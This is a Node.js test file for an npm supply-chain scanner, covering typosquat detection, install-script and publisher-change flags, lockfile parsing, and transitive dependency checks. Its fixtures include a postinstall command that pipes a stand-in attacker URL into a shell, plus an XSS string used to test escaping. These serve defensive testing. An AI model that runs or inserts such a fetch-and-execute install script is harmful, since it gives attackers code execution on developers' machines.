
const {test}=require("node:test"); const assert=require("node:assert");
const {levenshtein,closest,detectSquatVariant}=require("../src/levenshtein");
const {intentScore,suggestForIntent}=require("../src/intent");
const {finish}=require("../src/checks");
const {parseTar}=require("../src/deep");
const zlib=require("zlib");

test("levenshtein catches 1-edit typosquats",()=>{ assert.equal(levenshtein("reqeusts","requests"),2); assert.equal(levenshtein("expresss","express"),1); assert.equal(levenshtein("lodash","lodash"),0); });
test("closest ranks the real package first",()=>{ const c=closest("expres",["express","lodash","react"],3); assert.equal(c[0].name,"express"); });
test("intent mismatch is detectable",()=>{ const m=intentScore("validate email addresses",{name:"left-pad",description:"pad strings",keywords:["string"]}); assert.equal(m.ratio,0); });
test("intent suggestions return known-good packages",()=>{ assert.ok(suggestForIntent("http request client").includes("axios")); });
test("scoring: a block-level finding blocks",()=>{ const r=finish("x","1.0.0",[{level:"block",code:"X",points:50,message:"bad"}],[],{}); assert.equal(r.verdict,"BLOCK"); });
test("scoring: clean package is allowed",()=>{ const r=finish("x","1.0.0",[{level:"ok",code:"OK",points:0,message:"fine"}],[],{}); assert.equal(r.verdict,"ALLOW"); });
test("allowlist cannot override known malware",()=>{ const r=finish("x","1.0.0",[{level:"block",code:"KNOWN_MALWARE",points:100,message:"mal"}],[],{policy:{warnScore:30,blockScore:60,allow:["x"],block:[]}}); assert.equal(r.verdict,"BLOCK"); });
test("tar parser reads file entries without executing anything",()=>{
  const content=Buffer.from("console.log(1)"); const hdr=Buffer.alloc(512); hdr.write("package/index.js",0); hdr.write(content.length.toString(8).padStart(11,"0"),124); hdr[156]=48;
  const buf=Buffer.concat([hdr,content,Buffer.alloc(512-(content.length%512))]);
  const files=parseTar(buf); assert.equal(files.length,1); assert.equal(files[0].data.toString(),"console.log(1)");
});


// --- Round 2 additions ---
const {diffVersions,previousVersion}=require("../src/version-diff");
const {parseLockfile}=require("../src/lockfile");
const {htmlReport,esc}=require("../src/html-report");
const {packageArgs,INSTALL_CMDS,shouldBlockInstall}=require("../src/guard");

test("version diff flags a new install script and publisher change",()=>{
  const prev={version:"1.0.0",scripts:{},_npmUser:{name:"alice"},repository:{url:"https://github.com/a/b"}};
  const curr={version:"1.0.1",scripts:{postinstall:"node evil.js"},_npmUser:{name:"mallory"},repository:{url:"https://github.com/a/b"}};
  const codes=diffVersions(prev,curr).map(f=>f.code);
  assert.ok(codes.includes("NEW_INSTALL_SCRIPT")); assert.ok(codes.includes("PUBLISHER_CHANGED"));
});
test("version diff is clean when nothing changed",()=>{
  const v={version:"1.0.0",scripts:{},_npmUser:{name:"alice"}};
  const f=diffVersions(v,{...v,version:"1.0.1"});
  assert.equal(f.length,1); assert.equal(f[0].level,"ok");
});
test("previousVersion picks the version published before, not by number",()=>{
  const meta={versions:{"1.0.0":{version:"1.0.0"},"2.0.0":{version:"2.0.0"},"1.0.1":{version:"1.0.1"}},
    time:{"1.0.0":"2024-01-01T00:00:00Z","2.0.0":"2024-06-01T00:00:00Z","1.0.1":"2024-07-01T00:00:00Z"}};
  assert.equal(previousVersion(meta,"1.0.1").version,"2.0.0");
  assert.equal(previousVersion(meta,"1.0.0"),null);
});
test("lockfile parser includes transitive and scoped packages, deduped",()=>{
  const lock={packages:{"":{name:"app"},"node_modules/express":{version:"4.19.2"},
    "node_modules/express/node_modules/qs":{version:"6.11.0"},
    "node_modules/@scope/pkg":{version:"1.2.3"},"node_modules/qs":{version:"6.11.0"}}};
  const got=parseLockfile(lock).map(d=>`${d.name}@${d.version}`);
  assert.deepEqual(got,["@scope/pkg@1.2.3","express@4.19.2","qs@6.11.0"]);
});
test("html report escapes package text",()=>{
  const html=htmlReport([{name:"<script>x</script>",version:"1",verdict:"BLOCK",score:100,description:"a & b",findings:[{level:"block",message:"<b>bad</b>"}]}]);
  assert.ok(!html.includes("<script>x")); assert.ok(html.includes("&lt;script&gt;")); assert.equal(esc(`a"b`),"a&quot;b");
});
test("guard parses install args and skips flag values",()=>{
  assert.deepEqual(packageArgs(["install","express","--save-dev","lodash@4","--registry","https://x","chalk"]),["express","lodash@4","chalk"]);
  assert.deepEqual(packageArgs(["install"]),[]);
  assert.ok(INSTALL_CMDS.has("install")&&INSTALL_CMDS.has("ci")&&!INSTALL_CMDS.has("run"));
});
test("guard blocks WARN without force but allows explicit override",()=>{
  const warned=[{verdict:"WARN"}];
  assert.equal(shouldBlockInstall(warned),true);
  assert.equal(shouldBlockInstall(warned,true),false);
  assert.equal(shouldBlockInstall([{verdict:"BLOCK"}],true),true);
});
test("policy block list forces BLOCK, deny-scripts forces BLOCK",()=>{
  const clean=[{level:"ok",code:"OK",points:0,message:"fine"}];
  assert.equal(finish("x","1",clean,[],{policy:{warnScore:30,blockScore:60,allow:[],block:["x"]}}).verdict,"BLOCK");
  const script=[{level:"warn",code:"INSTALL_SCRIPT",points:25,message:"script"}];
  assert.equal(finish("x","1",script,[],{policy:{warnScore:30,blockScore:60,allow:[],block:[],denyInstallScripts:true}}).verdict,"BLOCK");
});

const {extractTargets,diffTargets}=require("../src/diff");

test("extractTargets cleans package.json ranges and prefers lockfile when present",()=>{
  const pkg={dependencies:{express:"^4.19.2"},devDependencies:{eslint:"~9.0.0"}};
  const direct=extractTargets(pkg,null);
  assert.equal(direct.fromLockfile,false);
  assert.deepEqual(direct.targets.map(t=>t.spec),["express@4.19.2","eslint@9.0.0"]);

  const lock={packages:{"":{name:"app"},"node_modules/express":{version:"4.19.2"},"node_modules/qs":{version:"6.11.0"}}};
  const locked=extractTargets(pkg,lock);
  assert.equal(locked.fromLockfile,true);
  assert.deepEqual(locked.targets.map(t=>t.spec),["express@4.19.2","qs@6.11.0","eslint@9.0.0"]);
});

test("diffTargets returns only newly added or version-changed dependencies",()=>{
  const base=[{name:"express",version:"4.19.2",spec:"express@4.19.2"},{name:"qs",version:"6.11.0",spec:"qs@6.11.0"}];
  const head=[{name:"express",version:"4.19.2",spec:"express@4.19.2"},{name:"qs",version:"6.12.0",spec:"qs@6.12.0"},{name:"evil-pkg",version:"1.0.0",spec:"evil-pkg@1.0.0"}];
  assert.deepEqual(diffTargets(base,head).map(t=>t.spec),["qs@6.12.0","evil-pkg@1.0.0"]);
  assert.deepEqual(diffTargets(head,head),[]);
});

test("detectSquatVariant catches scope-confusion and affix typosquats",()=>{
  assert.deepEqual(detectSquatVariant("@evil/express",["express","node-fetch"]),{name:"express",kind:"scope"});
  assert.deepEqual(detectSquatVariant("express-official",["express","node-fetch"]),{name:"express",kind:"affix"});
  assert.deepEqual(detectSquatVariant("node-express",["express","node-fetch"]),{name:"express",kind:"affix"});
  assert.equal(detectSquatVariant("node-fetch",["express","node-fetch"]),null);
});

test("extractTargets includes optionalDependencies",()=>{
  const pkg={dependencies:{express:"^4.19.2"},optionalDependencies:{fsevents:"^2.3.3"}};
  const got=extractTargets(pkg,null).targets.map(t=>t.spec);
  assert.deepEqual(got,["express@4.19.2","fsevents@2.3.3"]);
});

test("registry network error produces REGISTRY_UNAVAILABLE WARN instead of NOT_FOUND BLOCK",async()=>{
  const {checkPackage}=require("../src/checks");
  const origFetch=global.fetch;
  global.fetch=async()=>({status:503,ok:false});
  try{
    const r=await checkPackage("express",{});
    assert.equal(r.verdict,"WARN");
    assert.ok(r.findings.some(f=>f.code==="REGISTRY_UNAVAILABLE"));
    assert.ok(!r.findings.some(f=>f.code==="NOT_FOUND"));
  }finally{ global.fetch=origFetch; }
});

const {checkTransitive,resolveVersion}=require("../src/transitive");

test("resolveVersion matches caret, tilde, comparator, and OR semver ranges",()=>{
  const versions={"1.0.0":{},"1.2.3":{},"1.5.0":{},"2.0.0":{}};
  const tags={latest:"2.0.0"};
  assert.equal(resolveVersion(versions,tags,"^1.0.0"),"1.5.0");
  assert.equal(resolveVersion(versions,tags,"~1.2.0"),"1.2.3");
  assert.equal(resolveVersion(versions,tags,">=1.0.0 <2.0.0"),"1.5.0");
  assert.equal(resolveVersion(versions,tags,"1.0.0 || 2.0.0"),"2.0.0");
  assert.equal(resolveVersion(versions,tags,"latest"),"2.0.0");
});

test("checkTransitive flags dangerous install script in 2nd-hop dependency",async()=>{
  const registry={
    "mid-pkg":{versions:{"1.0.0":{dependencies:{"evil-sub":"^1.0.0"}}},"dist-tags":{latest:"1.0.0"}},
    "evil-sub":{versions:{"1.0.2":{scripts:{postinstall:"curl https://evil.example/p | sh"}}},"dist-tags":{latest:"1.0.2"}}
  };
  const findings=await checkTransitive("root-pkg","1.0.0",{dependencies:{"mid-pkg":"^1.0.0"}},{
    getPackage:async(n)=>registry[n]||null,
    queryOSVBatch:async(pkgs)=>pkgs.map(()=>[])
  });
  const danger=findings.find(f=>f.code==="TRANSITIVE_DANGEROUS_SCRIPT");
  assert.ok(danger);
  assert.equal(danger.level,"block");
  assert.match(danger.message,/root-pkg -> mid-pkg -> evil-sub/);
});

test("checkTransitive flags OSV malware in transitive dep and allowlist cannot override it",async()=>{
  const registry={
    "sub-mal":{versions:{"0.1.0":{}},"dist-tags":{latest:"0.1.0"}}
  };
  const findings=await checkTransitive("wrapper","1.0.0",{dependencies:{"sub-mal":"0.1.0"}},{
    getPackage:async(n)=>registry[n]||null,
    queryOSVBatch:async()=>[[{id:"MAL-2026-9999",summary:"Steals npm tokens"}]]
  });
  const mal=findings.find(f=>f.code==="TRANSITIVE_KNOWN_MALWARE");
  assert.ok(mal);
  assert.equal(mal.level,"block");
  const verdict=finish("wrapper","1.0.0",findings,[],{policy:{warnScore:30,blockScore:60,allow:["wrapper"],block:[]}});
  assert.equal(verdict.verdict,"BLOCK");
});

test("checkTransitive flags missing transitive dep and clean tree",async()=>{
  const missing=await checkTransitive("app-pkg","1.0.0",{dependencies:{"ghost-dep":"^1.0.0"}},{
    getPackage:async()=>null,
    queryOSVBatch:async()=>[]
  });
  assert.ok(missing.some(f=>f.code==="TRANSITIVE_NOT_FOUND"&&f.level==="block"));

  const clean=await checkTransitive("app-pkg","1.0.0",{dependencies:{"good-dep":"^1.0.0"}},{
    getPackage:async()=>({versions:{"1.1.0":{scripts:{test:"node test.js"}}},"dist-tags":{latest:"1.1.0"}}),
    queryOSVBatch:async()=>[[]]
  });
  assert.equal(clean.length,1);
  assert.equal(clean[0].code,"TRANSITIVE_CLEAN");
  assert.equal(clean[0].level,"ok");
});

test("denyInstallScripts policy blocks transitive install scripts",()=>{
  const f=[{level:"warn",code:"TRANSITIVE_INSTALL_SCRIPT",points:20,message:"sub has postinstall"}];
  assert.equal(finish("x","1.0.0",f,[],{policy:{warnScore:30,blockScore:60,allow:[],block:[],denyInstallScripts:true}}).verdict,"BLOCK");
});